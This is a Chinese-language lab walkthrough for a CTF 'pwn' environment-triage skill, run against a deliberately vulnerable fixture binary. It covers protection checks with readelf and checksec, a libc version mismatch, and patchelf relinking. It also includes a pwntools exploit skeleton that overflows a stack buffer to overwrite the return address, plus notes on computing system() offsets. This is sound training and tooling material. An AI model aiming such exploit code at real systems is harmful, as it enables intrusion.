# pwn-env-triage-patch · 端到端演练（fixture `vuln`，真数字）

夹具：`G:\Handler\temp\_pwn-spec\fixtures\`（`vuln` / `vuln_canary` / `ls.elf` / `libc.so.6`）。
执行环境：Windows 侧跑 `helper.py`，WSL kali 侧跑 `patchelf` / `gdb` / `ldd`（同一份文件，路径 `/mnt/g/...`）。

---

## 1. 题面与产物

### 1.1 反推得到的题面（本 skill 只吃结构，题面用于交叉验证）

`vuln` 是个菜单笔记程序，六个功能：`1 add / 2 show / 3 edit / 4 del / 5 stack / 6 fmt`。
本演练只用两条：**5 = `read(0, rbp-0x50, 0x200)` 后 `printf("bye %s\n", buf)`**，**6 = `read(0, rbp-0x50, 0x100)` 后 `printf(buf)`**。

### 1.2 `handoff.json`（由 `consume-handoff` 校验通过的真实片段）

```json
{
  "file": "./vuln", "size": 16104,
  "sha256": "87b1171de02d8211b1cfc37d1d8755b250377e95bf746254239823e1e07bd55e",
  "arch": "x86-64", "machine_id": 62, "bits": 64, "endian": "little",
  "elf_class": "ELF64", "osabi": "UNIX - System V",
  "type": "EXEC", "pie": false, "entry": "0x4010b0", "imagebase": "0x0",
  "interp": "/lib64/ld-linux-x86-64.so.2",
  "needed": ["libc.so.6"],
  "phdrs": [{"name": "PT_GNU_STACK", "vaddr": "0x0", "filesz": "0x0", "flags": 6}],
  "protections": {"nx": true, "pie": false, "canary": false, "relro": "full",
                  "fortify": false, "got_writable": false, "got_addr": "0x403f98"},
  "imports": {"dynsym_count": 12,
              "dangers": [{"symbol": "read", "category": "stack", "und": true,
                           "plt_index": 3, "plt": "0x401060", "got": "0x403fc8"}],
              "plt": {"plt_base": "0x401020", "stride": "0x10", "count": 8}},
  "seccomp": {"verdict": "absent", "hits": [], "advice": "静态未见线索；仍建议 seccomp-tools dump 一次"},
  "next_actions": ["Full RELRO：改 GOT 路线关死，走栈上 ROP / FSOP"]
}
```

### 1.3 `checksec` 交叉验证

```
$ checksec --file=vuln
[*] 'G:\\Handler\\temp\\_pwn-spec\\fixtures\\vuln'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

两项与结构一致（Full RELRO、No PIE），另外三项（NX/Canary/Stripped）也一致。
**注意 `RELRO: Full` 这一格必须回到结构复核**——见 §3.1，checksec 只凭 `PT_GNU_RELRO` 存在就写 Full 的版本是存在的。

---

## 2. 静态定位（`readelf` 实证，不是"checksec 说"）

```
$ readelf -W -l vuln | egrep 'INTERP|GNU_STACK|GNU_RELRO|Requesting'
  INTERP         0x000374 0x0000000000400374 0x0000000000400374 0x00001c 0x00001c R   0x1
      [Requesting program interpreter: /lib64/ld-linux-x86-64.so.2]
  GNU_STACK      0x000000 0x0000000000000000 0x0000000000000000 0x000000 0x000000 RW  0x10
  GNU_RELRO      0x002d98 0x0000000000403d98 0x0000000000403d98 0x000268 0x000268 R   0x1
```

- `GNU_STACK ... RW`（无 `E`）→ **NX on**。判据是 flags 位，不是"有没有这个段"。
- `GNU_RELRO` 在，且下一条给出 `BIND_NOW`：

```
$ readelf -W -d vuln | egrep 'BIND_NOW|FLAGS|NEEDED|PLTGOT|JMPREL'
  0x0000000000000001 (NEEDED)       Shared library: [libc.so.6]
  0x0000000000000003 (PLTGOT)       0x403f98
  0x0000000000000017 (JMPREL)       0x400610
  0x000000000000001e (FLAGS)        BIND_NOW
  0x000000006ffffffb (FLAGS_1)      NOW
```

`PT_GNU_RELRO` + `DT_BIND_NOW` + `DF_1_NOW` 三条同时满足 → **full RELRO**，`.got`/`.got.plt` 在 `0x403f98`, 启动后只读。`DT_NEEDED` 只有 `libc.so.6`，没有 `RPATH`/`RUNPATH`（`triage` 的 `dynamic_runtime_lookup` 记"无"）。

符号面：

```
$ readelf -W -s vuln | grep -c __stack_chk_fail
0
$ readelf -W -s vuln | egrep ' (free|puts|printf|read|malloc)@'
     1: 0000000000000000     0 FUNC    GLOBAL DEFAULT   UND free@GLIBC_2.2.5
     3: 0000000000000000     0 FUNC    GLOBAL DEFAULT   UND puts@GLIBC_2.2.5
     4: 0000000000000000     0 FUNC    GLOBAL DEFAULT   UND printf@GLIBC_2.2.5
     5: 0000000000000000     0 FUNC    GLOBAL DEFAULT   UND read@GLIBC_2.2.5
```

无 `__stack_chk_fail` → **无 canary**。这与"源码里 `char[64]` 却实测偏移 88"是同一件事的两面：没有 canary 挡路，溢出可以一路写到返回地址。

`helper.py triage` 把这些字段化（真跑输出）：

```
file    : G:\Handler\temp\_pwn-spec\fixtures\vuln (16104 bytes, sha256 87b1171de02d8211)
elf     : ELF64 x86-64 little  type=EXEC  entry=0x4010b0
interp  : /lib64/ld-linux-x86-64.so.2
needed  : libc.so.6
protect : NX=True PIE=False Canary=False RELRO=full FORTIFY=False GOT=readonly@0x403f98
imports : dynsym=12  dangers=4  plt=0x401020
  0    free             heap       plt=0x401030 got=0x403fb0
  2    printf           fmt        plt=0x401050 got=0x403fc0
  3    read             stack      plt=0x401060 got=0x403fc8
  6    malloc           heap       plt=0x401090 got=0x403fe0
seccomp : absent  (static-scan（未经 dump 的一切结论都只是线索）)
```

---

## 3. 动态实测（libc 身份与 patchelf 验收）

### 3.1 夹具 libc 与运行时 libc 不是同一份（本次演练最大的坑）

```
$ sha256sum libc.so.6 /usr/lib/x86_64-linux-gnu/libc.so.6
60e497ccae98697a7aa6299c2c1cc4c248a6fb901341d1a2ac0da6f7485e2f27  libc.so.6
2c8b2f031b1fc37db0f77c1696e214d49e6e9f4ffbe8e909b17bf44f5f2757d9  /usr/lib/x86_64-linux-gnu/libc.so.6

$ strings -a libc.so.6 | grep -m1 'GNU C Library'
GNU C Library (Debian GLIBC 2.42-13) stable release version 2.42.
$ strings -a /usr/lib/x86_64-linux-gnu/libc.so.6 | grep -m1 'GNU C Library'
GNU C Library (Debian GLIBC 2.43-8) stable release version 2.43.
$ ldd --version | head -1
ldd (Debian GLIBC 2.43-8) 2.43
```

`patch-plan` 直接把这层关系判成 FAIL（`rc=1`）：

```
$ python3 helper.py patch-plan --elf ./vuln --libc ./libc.so.6 --ld $TEMP/ld-linux-x86-64.so.2
libc    : 2.42  sha256=60e497ccae98697a
ld      : 2.43  sha256=5836a6b4ed5f69f0
check   : [FAIL] libc↔ld 同源（版本串一致） (libc=2.42 ld=2.43)
check   : [ok] libc/ld 不是同一个文件 (sha256 60e497ccae98697a vs 5836a6b4ed5f69f0)
check   : [ok] libc 的 DT_NEEDED 指向 ld-linux (ld-linux-x86-64.so.2)
warn    : libc 与 ld 版本不同源：启动即 symbol lookup error
```

换成一配对（系统 2.43 libc + 2.43 ld）后三条全 `ok`、`rc=0`。

### 3.2 patchelf 真实行为（patchelf 0.18.0）

```
$ patchelf --print-interpreter vuln_patched
/lib64/ld-linux-x86-64.so.2
$ patchelf --set-interpreter /tmp/patA/lib/ld-linux-x86-64.so.2 \
           --set-rpath /tmp/patA/lib vuln_patched
$ patchelf --print-interpreter vuln_patched
/tmp/patA/lib/ld-linux-x86-64.so.2
$ patchelf --print-rpath vuln_patched
/tmp/patA/lib
$ readelf -W -d vuln_patched | egrep 'RPATH|RUNPATH'
 0x000000000000001d (RUNPATH)            Library runpath: [/tmp/patA/lib]
$ ldd vuln_patched
    linux-vdso.so.1 (0x00007fff4c3f2000)
    libc.so.6 => /tmp/patA/lib/libc.so.6 (0x00007bc364e42000)
    /tmp/patA/lib/ld-linux-x86-64.so.2 => /lib64/ld-linux-x86-64.so.2 (0x00007bc36503a000)
```

三个结论都来自回显，不是推测：

1. `--set-rpath` 默认写 **`DT_RUNPATH`（0x1d）**，不是 `DT_RPATH`；`--force-rpath` 才写 `0xf`。
2. `ldd` 里 `libc.so.6 => /tmp/patA/lib/libc.so.6` —— 只有这一行才算换成功。
3. 第三行 `…ld-linux-x86-64.so.2 => /lib64/…` 是坑：**ld 不该和 libc 放同一个 rpath 目录**（libc 的 `DT_NEEDED` 里有 `ld-linux-x86-64.so.2`）。

### 3.3 忘掉 rpath 会静默回落（这是"等于没换"）

```
$ patchelf --set-rpath /tmp/patA/empty vuln_patched     # 空目录
$ ldd vuln_patched | grep libc
    libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007…)
$ printf '7\n' | ./vuln_patched
1) add 2) show 3) edit 4) del 5) stack 6) fmt            # 照跑，一点不报错
```

RUNPATH 目录里没有该库时，loader 继续走默认路径。**"程序能跑"从来不是验收条件，`ldd` 的解析结果才是。**

---

## 4. 完整 exp（`gen-skeleton` 产物，可直接跑）

生成命令（在夹具目录内执行，路径用相对形式，换机器不用改）：

```
$ python3 helper.py gen-skeleton --bin ./vuln --libc ./libc.so.6 --brk 0x4014c9 --out artifacts/exp_skeleton.py
[ok] 骨架 → artifacts\exp_skeleton.py  (60 行, arch=amd64, break=0x4014c9)
```

产物（原样，60 行）：

```python
#!/usr/bin/env python3
"""exp 联调骨架（helper.py gen-skeleton 生成）—— LOCAL / REMOTE / GDB 三态。

用法:
  python3 exp.py            # 本地进程
  python3 exp.py gdb        # gdb 在 READ_CALL 下断
  python3 exp.py remote HOST PORT

交互串（MENU / SAY）是夹具 vuln 实测的：菜单末行 "6) fmt"、读前打印的 "say:"。
换题时改这两行，其余（保护面、libc 身份、断点）不动。
"""
import sys

from pwn import *

context.log_level = "info"
context.arch = "amd64"
context.os = "linux"
context.binary = elf = ELF('./vuln', checksec=True)
libc = ELF('./libc.so.6', checksec=False) if True else None

HOST, PORT = "127.0.0.1", 1337
MENU = b"6) fmt\n"           # 菜单最后一行（实测）
SAY = b"say:"                 # option 5 在 read 前打印（实测）
OFFSET_RET = 0x58             # cyclic 实测值；换题必须重测，别用"帧大小+8"
READ_CALL = 0x4014c9          # option 5 的 read@plt 调用点
GDB_SCRIPT = "set pagination off\nb *%#x\ncontinue\n" % READ_CALL


def start():
    mode = sys.argv[1] if len(sys.argv) > 1 else "local"
    if mode == "remote":
        host = sys.argv[2] if len(sys.argv) > 2 else HOST
        port = int(sys.argv[3]) if len(sys.argv) > 3 else PORT
        return remote(host, port)
    if mode == "gdb":
        return gdb.debug(['./vuln'], gdbscript=GDB_SCRIPT)
    return process('./vuln')


def libc_base_ok(leak):
    """拿到 libc 落点后先做页对齐自检：通过才说明手上 libc 与运行时同源。"""
    anchor = 0x81d60
    if not leak:
        return None
    base = leak - anchor
    return base if (base & 0xFFF) == 0 else None


io = start()
io.sendlineafter(MENU, b"5")     # 5 = stack：read(0, rbp-0x50, 0x200) 后 printf(bye %s)
io.recvuntil(SAY)
io.send(b"A" * OFFSET_RET + p64(READ_CALL))     # 最小 PoC：返回地址踩成已知地址，便于 grep
try:
    print(io.recvrepeat(1.0).decode("latin1")[-400:])
    print("[next] 用 gen-gdb / cyclic -l 定位真实偏移，再把 READ_CALL 换成链首")
except EOFError:
    print("[!] 进程已崩：回 gdb 看 $pc 与 [rsp]，用 cyclic -l 反查偏移")
io.close()
```

真跑（WSL，夹具目录内）：

```
$ python3 sk.py
[x] Starting local process './vuln'
[+] Starting local process './vuln': pid 371

bye AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAÉ@
1) add 2) show 3) edit 4) del 5) stack 6) fmt

[next] 用 gen-gdb / cyclic -l 定位真实偏移，再把 READ_CALL 换成链首
[*] Stopped process './vuln' (pid 371)
```

回显末尾的 `É@` 就是 `p64(0x4014c9)` 的两个字节（`c9 40`）——**返回地址确实被踩到了**，
并且因为踩成的是合法的 `call read` 指令地址，程序没有崩，正好用来确认"偏移和落点都对"。
下一步把 `READ_CALL` 换成链首（或 `0x401534` 的 `ret` 触发崩点）再取偏移。

---

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_prot_vuln_elf", title="证据：vuln 保护面（ELF 结构）",
    kind="evidence",
    summary="EXEC 非 PIE；PT_GNU_STACK RW → NX=on；PT_GNU_RELRO + DT_BIND_NOW + FLAGS_1 NOW → full RELRO；dynsym 无 __stack_chk_fail → 无 canary；entry 0x4010b0。",
    parent_ids=["bin_vuln_401000"], edge_label="verifies",
    address="0x403f98",
    extracted_data=[{"label": "nx", "value": "on", "note": "PT_GNU_STACK flags=0x6"},
                    {"label": "relro", "value": "full", "note": "DT_BIND_NOW + DF_1_NOW"},
                    {"label": "canary", "value": "off", "note": "dynsym 无 __stack_chk_fail"},
                    {"label": "got", "value": "0x403f98", "note": "RELRO 后只读"}],
    evidence_path="artifacts/triage_vuln.json")

canvas_upsert_node(node_id="ev_libc_mismatch_242_vs_243", title="证据：夹具 libc(2.42-13) ≠ 运行时 libc(2.43-8)",
    kind="evidence",
    summary="sha256 60e497cc… 与 2c8b2f03… 不同；puts 落点从 0x82060 变 0x81d60，直接拿夹具偏移算 system 必崩在 do_system。",
    parent_ids=["ev_prot_vuln_elf"], edge_label="refutes",
    extracted_data=[{"label": "fixture", "value": "60e497cc… (2.42-13)"},
                    {"label": "runtime", "value": "2c8b2f03… (2.43-8)"},
                    {"label": "puts", "value": "0x82060 → 0x81d60"}],
    evidence_path="artifacts/patch_plan.json")

canvas_upsert_node(node_id="act_patch_libc_ld", title="动作：patchelf 换 libc+ld 并用 ldd 验收",
    kind="action",
    summary="--set-interpreter /tmp/patA/lib/ld-linux-x86-64.so.2 + --set-rpath /tmp/patA/lib；ldd 必须显示 libc.so.6 => /tmp/patA/lib/libc.so.6。",
    parent_ids=["ev_libc_mismatch_242_vs_243"], edge_label="pivots",
    extracted_data=[{"label": "runpath", "value": "/tmp/patA/lib", "note": "DT_RUNPATH 0x1d"},
                    {"label": "ldd", "value": "libc.so.6 => /tmp/patA/lib/libc.so.6"},
                    {"label": "pitfall", "value": "目录缺库 → 静默回落 /lib/x86_64-linux-gnu"}])

canvas_group_nodes(group_id="grp_env_vuln", title="环境面：vuln（换 libc 前）",
    summary="结构保护面 + libc 身份两跳 + patchelf 动作；卡点：夹具 libc 与运行时不同源。",
    member_ids=["ev_prot_vuln_elf", "ev_libc_mismatch_242_vs_243", "act_patch_libc_ld"],
    parent_ids=["bin_vuln_401000"], collapsed_default=True)
```

---

## 6. 失败路径（这次真踩到的三个）

### 6.1 拿夹具 libc 的偏移去打运行时 libc：崩在 `do_system` 而不是拿到 shell

用 `puts=0x82060`（2.42）算出来的 `system` 落点，在 2.43 的进程里并不是 `system`，链跑进去后
`bt` 第一帧是 `do_system`，第二帧全是垃圾——现象上像"对齐问题"，实际是**libc 身份不对**。

定位命令（一条就够）：

```
$ sha256sum ./libc.so.6 /usr/lib/x86_64-linux-gnu/libc.so.6
$ python3 helper.py patch-plan --elf ./bin --libc ./libc.so.6 --ld ./ld-linux-x86-64.so.2 --json | grep -A2 同源
```

### 6.2 rpath 指到空目录：程序照跑，偏移全错

见 §3.3。`ldd` 一行就破案；不看 `ldd` 会以为是"exp 写错了"。

### 6.3 把 ld 塞进 rpath 目录：libc 的 NEEDED 被再解析一次

`ldd` 多出的那行 `/tmp/patA/lib/ld-linux-x86-64.so.2 => /lib64/ld-linux-x86-64.so.2` 就是证据。
处置：`mkdir /tmp/patA/ld && mv lib/ld-linux* ld/`，`--set-interpreter` 指到 `ld/`。

---

## 7. 验收（三条判定，逐条可复核）

1. **保护面来自结构**：`readelf -l` 的 `GNU_STACK RW`、`readelf -d` 的 `BIND_NOW/FLAGS_1 NOW`、
   `readelf -s` 里 `__stack_chk_fail` 计数 0——三条命令的输出都在 §2 里贴了。
2. **libc 身份钉死**：`sha256` + 版本串（2.43-8）+ `ldd --version` 三者一致，且 `patch-plan` 的
   `libc↔ld 同源` 为 `ok`；夹具 2.42 那份只作为"对照样本"，不参与算偏移。
3. **跳板可验收**：`ldd ./vuln_patched` 必须出现 `libc.so.6 => <你指定的绝对路径>`；
   本节 §3.2 的回显满足这一条，§3.3 的反例不满足。
